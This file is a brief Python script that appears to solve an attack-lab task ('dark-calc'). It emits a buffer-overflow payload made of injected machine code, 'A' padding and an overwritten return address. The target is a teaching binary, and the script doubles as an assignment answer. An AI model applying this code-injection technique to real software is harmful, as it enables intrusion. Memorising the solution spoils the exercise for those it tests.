#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b"\xbf\x04\x00\x00\x00\x68\x87\x1a\x40\x00\xc3" + b"A" * 13 + (0x721000800fd0).to_bytes(8, "little")

sys.stdout.buffer.write(payload)
